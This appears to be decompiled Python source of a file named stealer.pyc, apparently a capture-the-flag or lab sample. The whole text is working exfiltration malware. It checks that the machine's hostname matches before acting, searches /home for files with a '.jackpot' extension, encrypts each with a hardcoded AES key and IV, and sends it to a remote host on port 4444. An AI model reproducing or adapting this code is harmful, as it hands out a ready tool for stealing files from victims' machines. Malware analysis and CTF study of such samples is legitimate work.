# Source Generated with Decompyle++
# File: stealer.pyc (Python 3.10)

import os
import socket
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
KEY = b'J4ckp0tH4ck3rKey'
IV = b'Iv_For_Exf1ltr8!'
HOST = '172.20.0.3'
PORT = 4444

def run():
    if socket.gethostname() != 'b0x':
        raise SystemExit
    for root, _, files in os.walk('/home'):
        for f in files:
            if f.endswith('.jackpot'):
                data = open(os.path.join(root, f), 'rb').read()
                enc = AES.new(KEY, AES.MODE_CBC, IV).encrypt(pad(data, 16))
                s = socket.socket()
                s.connect((HOST, PORT))
                s.sendall(f.encode() + b'\n' + enc)
                s.close()

run()
